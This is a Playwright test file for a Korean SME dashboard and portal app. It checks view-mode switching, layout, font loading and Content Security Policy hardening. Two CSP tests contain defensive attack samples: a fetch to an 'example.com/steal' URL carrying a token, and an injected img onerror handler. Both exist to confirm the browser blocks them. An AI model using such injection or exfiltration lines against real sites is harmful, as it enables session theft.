import { expect, test, type Page } from '@playwright/test';
import { freshStart, noHorizontalOverflow, watchErrors } from './helpers';

/** Q14: 기본 보기 / 간편하게 보기 — same data and functions, preference persisted, context kept. */
async function setView(page: Page, v: 'standard' | 'simple') {
  await page.getByTestId(`view-toggle-${v}`).first().click();
  await expect(page.locator('html')).toHaveAttribute('data-view', v);
}

test('simple view: decision-first summary, same numbers, preference survives reload, breadcrumb present', async ({ page }) => {
  const errors = watchErrors(page);
  await freshStart(page);
  await page.goto('/sme/ax');
  await expect(page.getByTestId('breadcrumb')).toContainText('대표 대시보드');
  // standard: late-risk KPI value
  const kpiText = await page.locator('button:has-text("납기 위험")').first().innerText();
  const n = /(\d+)건/.exec(kpiText)?.[1];
  await setView(page, 'simple');
  await expect(page.getByTestId('simple-summary')).toBeVisible();
  await expect(page.getByTestId('simple-kpi').first()).toContainText(`${n}건`); // identical engine result
  await page.reload();
  await expect(page.locator('html')).toHaveAttribute('data-view', 'simple');
  await expect(page.getByTestId('simple-summary')).toBeVisible();
  // full view is still reachable (not deleted)
  await page.getByTestId('simple-more').click();
  await expect(page.locator('button:has-text("이번 달 수주금액")')).toBeVisible();
  expect(errors).toEqual([]);
});

test('switching modes keeps the search text and the open tab (state is preserved, not re-run)', async ({ page }) => {
  await freshStart(page);
  await page.goto('/sme/ax/requests');
  const search = page.getByTestId('requests-table').getByLabel('목록 검색');
  await search.fill('NS-110');
  await setView(page, 'simple');
  await expect(page.getByTestId('simple-summary')).toContainText('지금 처리할 일');
  await page.getByTestId('simple-more').click();
  await expect(search).toHaveValue('NS-110');
  await setView(page, 'standard');
  await expect(search).toHaveValue('NS-110');
});

test('simple view keeps every function: customer accepts a quote and a worker can still record a step', async ({ page }) => {
  await freshStart(page);
  await page.goto('/sme/portal');
  await page.getByTestId('portal-view-toggle-simple').click(); // the portal has its own switch; the preference is shared
  await expect(page.locator('html')).toHaveAttribute('data-view', 'simple');
  await page.goto('/sme/portal/my');
  await expect(page.getByTestId('simple-summary')).toBeVisible();
  const btn = page.getByTestId('simple-my-quotes');
  if (await btn.count()) {
    await btn.click();
    await expect(page.locator('[data-testid^="accept-"]').first()).toBeVisible();
  }
  await page.goto('/sme/ax');
  await page.waitForFunction(() => !!localStorage.getItem('gmx:demo:v1:demo-sme')); // the store writes after mount
  const wo = await page.evaluate(() => { const d = JSON.parse(localStorage.getItem('gmx:demo:v1:demo-sme')!); return Object.values(d.workOrders as Record<string, { id: string; status: string }>).find((w) => w.status === 'in_progress')!.id; });
  await page.goto(`/sme/ax/work-orders/${wo}`);
  await expect(page.getByTestId('simple-progress')).toBeVisible();
  await expect(page.getByTestId('step-submit')).toBeVisible();
  await expect(page.locator('ol[aria-label="공정 진행"]')).toBeHidden();
});

test('simple view at 390px: no horizontal overflow on key screens', async ({ browser }) => {
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true });
  const page = await ctx.newPage();
  await page.goto('/');
  await page.evaluate(() => localStorage.setItem('gmx:prefs:v1', JSON.stringify({ view: 'simple' })));
  for (const r of ['/sme/ax', '/sme/ax/requests', '/sme/ax/planning', '/sme/ax/coach', '/sme/ax/evidence', '/gm/ax/rnd', '/sme/portal', '/sme/portal/my']) {
    await page.goto(r);
    await expect(page.getByTestId('simple-summary').first()).toBeVisible();
    await noHorizontalOverflow(page);
  }
  await ctx.close();
});

/** Q15 runtime check: no element in the page body has a one-sided accent border (computed style). */
async function oneSidedBorders(page: Page): Promise<string[]> {
  return page.evaluate(() => {
    const bad: string[] = [];
    for (const el of Array.from(document.querySelectorAll('main *, [role="dialog"] *'))) {
      const h = el as HTMLElement;
      if (h.closest('[role="tablist"], table, thead, tbody, tr, nav')) continue; // structural lines (allowed)
      const cs = getComputedStyle(h);
      const w = [cs.borderTopWidth, cs.borderRightWidth, cs.borderBottomWidth, cs.borderLeftWidth].map(parseFloat);
      const c = [cs.borderTopColor, cs.borderRightColor, cs.borderBottomColor, cs.borderLeftColor];
      const s = [cs.borderTopStyle, cs.borderRightStyle, cs.borderBottomStyle, cs.borderLeftStyle];
      const visible = w.map((x, i) => x > 0 && s[i] !== 'none');
      const n = visible.filter(Boolean).length;
      if (n === 0) continue;
      const maxW = Math.max(...w);
      const unequalWidth = n === 4 && new Set(w).size > 1;
      const oneSideThick = n < 4 && maxW >= 2;
      const colorAccent = n === 4 && new Set(c).size > 1;
      if (unequalWidth || oneSideThick || colorAccent) bad.push(`${h.tagName.toLowerCase()}.${String(h.className).slice(0, 60)}`);
    }
    // edge strips: a thin, coloured, absolutely positioned element hugging one edge of its parent
    for (const el of Array.from(document.querySelectorAll('body *'))) {
      const h = el as HTMLElement;
      const cs = getComputedStyle(h);
      if (cs.position !== 'absolute' || cs.display === 'none') continue;
      const bg = cs.backgroundColor;
      if (!bg || bg === 'transparent' || /rgba\([^)]*,\s*0\)$/.test(bg)) continue;
      const r = h.getBoundingClientRect();
      const p = h.offsetParent?.getBoundingClientRect();
      if (!p || r.width === 0 || r.height === 0) continue;
      // a progress-bar fill fills its own thin track (same height/width as the parent) — that is not a strip
      const vertical = r.width <= 6 && r.height >= 12 && r.width < p.width - 2 && (Math.abs(r.left - p.left) < 2 || Math.abs(r.right - p.right) < 2);
      const horizontal = r.height <= 6 && r.width >= 24 && r.height < p.height - 2 && (Math.abs(r.top - p.top) < 2 || Math.abs(r.bottom - p.bottom) < 2);
      if (vertical || horizontal) bad.push(`strip ${h.tagName.toLowerCase()}.${String(h.className).slice(0, 60)}`);
    }
    return bad.slice(0, 10);
  });
}

test('Q15: no one-sided accent borders or edge strips on dashboards, portal and AI panel — all 7 themes, both views', async ({ page }) => {
  await freshStart(page);
  for (const theme of ['t1', 't2', 't3', 't4', 't5', 't6', 't7']) {
    for (const view of ['standard', 'simple']) {
      await page.goto('/');
      await page.evaluate(([t, v]) => localStorage.setItem('gmx:prefs:v1', JSON.stringify({ theme: t, view: v })), [theme, view]);
      for (const r of ['/sme/ax', '/gm/ax', '/sme/portal', '/gm/portal/products']) {
        await page.goto(r);
        await page.waitForTimeout(250);
        expect(await oneSidedBorders(page), `${r} ${theme} ${view}`).toEqual([]);
      }
    }
  }
  await page.goto('/sme/ax');
  await page.getByTestId('ai-dashboard').click();
  await expect(page.getByTestId('ai-headline')).toBeVisible();
  expect(await oneSidedBorders(page), 'AI panel').toEqual([]);
});

test('Q13: Noto Sans KR is really loaded for Korean glyphs in every used weight; forms and SVG inherit it', async ({ page }) => {
  await freshStart(page);
  await page.goto('/sme/ax/requests');
  const r = await page.evaluate(async () => {
    await document.fonts.ready;
    const weights = [400, 500, 600, 700, 800];
    await Promise.all(weights.map((w) => document.fonts.load(`${w} 16px "Noto Sans KR"`, '가나다ABC123')));
    const loaded = weights.map((w) => document.fonts.check(`${w} 16px "Noto Sans KR"`, '가'));
    const family = (el: Element | null) => (el ? getComputedStyle(el).fontFamily : '');
    const faces = Array.from(document.fonts).filter((f) => f.family.replace(/["']/g, '') === 'Noto Sans KR' && f.status === 'loaded').map((f) => f.weight);
    return {
      loaded,
      faces: [...new Set(faces)].sort(),
      body: family(document.body),
      input: family(document.querySelector('input')),
      button: family(document.querySelector('button')),
      synthesis: getComputedStyle(document.documentElement).fontSynthesis,
    };
  });
  expect(r.loaded.every(Boolean)).toBe(true);
  expect(r.body.startsWith('"Noto Sans KR"')).toBe(true);
  expect(r.input.startsWith('"Noto Sans KR"')).toBe(true);
  expect(r.button.startsWith('"Noto Sans KR"')).toBe(true);
  expect(r.synthesis).toBe('none');
  for (const w of ['400', '500', '600', '700', '800']) expect(r.faces).toContain(w);
});

test('CSP: pages run without violations; fetch/beacon/image requests to foreign hosts are blocked (top-level navigation is not covered by CSP — see BACKLOG B-04)', async ({ page }) => {
  const violations: string[] = [];
  page.on('console', (m) => { if (/Content Security Policy|Refused to/i.test(m.text())) violations.push(m.text()); });
  await freshStart(page);
  for (const r of ['/', '/sme/ax', '/gm/ax/formulation', '/sme/portal', '/gm/portal/products', '/sme/ax?frame=mobile']) {
    await page.goto(r);
    await page.waitForTimeout(300);
  }
  await page.goto('/sme/ax');
  await page.getByTestId('device-switch-dual').click(); // same-origin 390px iframe must load under the CSP
  await expect(page.getByTestId('device-frame')).toBeVisible();
  await page.waitForTimeout(800);
  expect(violations).toEqual([]);
  // an injected script could not exfiltrate the session token: connect-src is self-only
  const blocked = await page.evaluate(async () => {
    try {
      await fetch('https://example.com/steal?t=x', { mode: 'no-cors' });
      return false;
    } catch {
      return true;
    }
  });
  expect(blocked).toBe(true);
});

test('CSP nonce (B-04): every page response carries its own script nonce and no inline-script allowance; an injected inline handler does not run', async ({ page }) => {
  const scriptSrc = (h: { name: string; value: string }[]) => {
    const policy = h.filter((x) => x.name.toLowerCase() === 'content-security-policy').map((x) => x.value).find((v) => v.includes('script-src')) ?? '';
    return policy.split(';').map((d) => d.trim()).find((d) => d.startsWith('script-src ')) ?? '';
  };
  const a = scriptSrc(await (await page.goto('/sme/ax'))!.headersArray());
  const b = scriptSrc(await (await page.goto('/gm/portal'))!.headersArray());
  expect(a).toMatch(/^script-src 'self' 'nonce-[A-Za-z0-9+/=]{16,}' 'strict-dynamic'$/);
  expect(a).not.toContain('unsafe-inline');
  expect(a).not.toContain('unsafe-eval');
  expect(a, 'a fresh nonce per response').not.toEqual(b);
  // the app itself still runs (its scripts carry the nonce): the portal home is interactive
  await expect(page.getByTestId('portal-header')).toBeVisible();
  // an HTML-injection payload (inline event handler) is refused, so it cannot read the session or navigate away
  await page.evaluate(() => {
    (window as unknown as { __pwned?: number }).__pwned = undefined;
    document.addEventListener('securitypolicyviolation', () => ((window as unknown as { __blocked?: number }).__blocked = 1));
    const d = document.createElement('div');
    d.innerHTML = '<img src="/no-such-image.png" onerror="window.__pwned=1">';
    document.body.appendChild(d);
  });
  await page.waitForTimeout(800);
  const r = await page.evaluate(() => ({ pwned: (window as unknown as { __pwned?: number }).__pwned, blocked: (window as unknown as { __blocked?: number }).__blocked }));
  expect(r.pwned, 'injected handler must not run').toBeUndefined();
  expect(r.blocked, 'the browser reports the blocked handler').toBe(1);
});

test('CSP floor (red team round 6): responses outside the page middleware still forbid inline scripts; a document prefetch gets the nonce policy', async ({ request }) => {
  const policyOf = (h: Record<string, string>) => h['content-security-policy'] ?? '';
  const directive = (p: string, name: string) => p.split(';').map((d) => d.trim()).find((d) => d.startsWith(`${name} `)) ?? '';
  for (const path of ['/api/nothing-here', '/assets/nothing-here.png']) {
    const p = policyOf((await request.get(path)).headers());
    expect(directive(p, 'script-src'), path).toBe("script-src 'self'");
    expect(directive(p, 'default-src'), path).toBe("default-src 'self'");
    expect(directive(p, 'connect-src'), path).toBe("connect-src 'self'");
    expect(directive(p, 'script-src'), path).not.toContain('unsafe-inline');
  }
  const pre = (await request.get('/sme/ax', { headers: { Purpose: 'prefetch' } })).headers()['content-security-policy'] ?? '';
  expect(pre).toMatch(/script-src 'self' 'nonce-[A-Za-z0-9+/=]{16,}' 'strict-dynamic'/);
  // (re-review) a request carrying Next's prefetch header is no longer skipped by the page policy
  const rsc = (await request.get('/sme/ax', { headers: { 'next-router-prefetch': '1' } })).headers()['content-security-policy'] ?? '';
  expect(rsc).toMatch(/script-src 'self' 'nonce-[A-Za-z0-9+/=]{16,}' 'strict-dynamic'/);
});

test('(re-review) a missing /api or /assets address answers a plain 404 (not a blank HTML page); real files still load', async ({ request }) => {
  const api = await request.get('/api/nothing-here');
  expect(api.status()).toBe(404);
  expect(await api.json()).toMatchObject({ ok: false, error: { code: 'NOT_FOUND' } });
  expect((await request.post('/api/nothing-here', { data: {} })).status()).toBe(404);
  const asset = await request.get('/assets/nothing-here.png');
  expect(asset.status()).toBe(404);
  expect(asset.headers()['content-type']).toContain('text/plain');
  expect(await asset.text()).toContain('찾을 수 없습니다');
  expect((await request.get('/assets/sme/products/ns-100.webp')).status()).toBe(200);
  // the DEMO build keeps the LIVE API switched off (still its own 404, not the catch-all)
  expect(((await (await request.get('/api/live/snapshot')).json()) as { error: { message: string } }).error.message).toContain('DEMO');
});
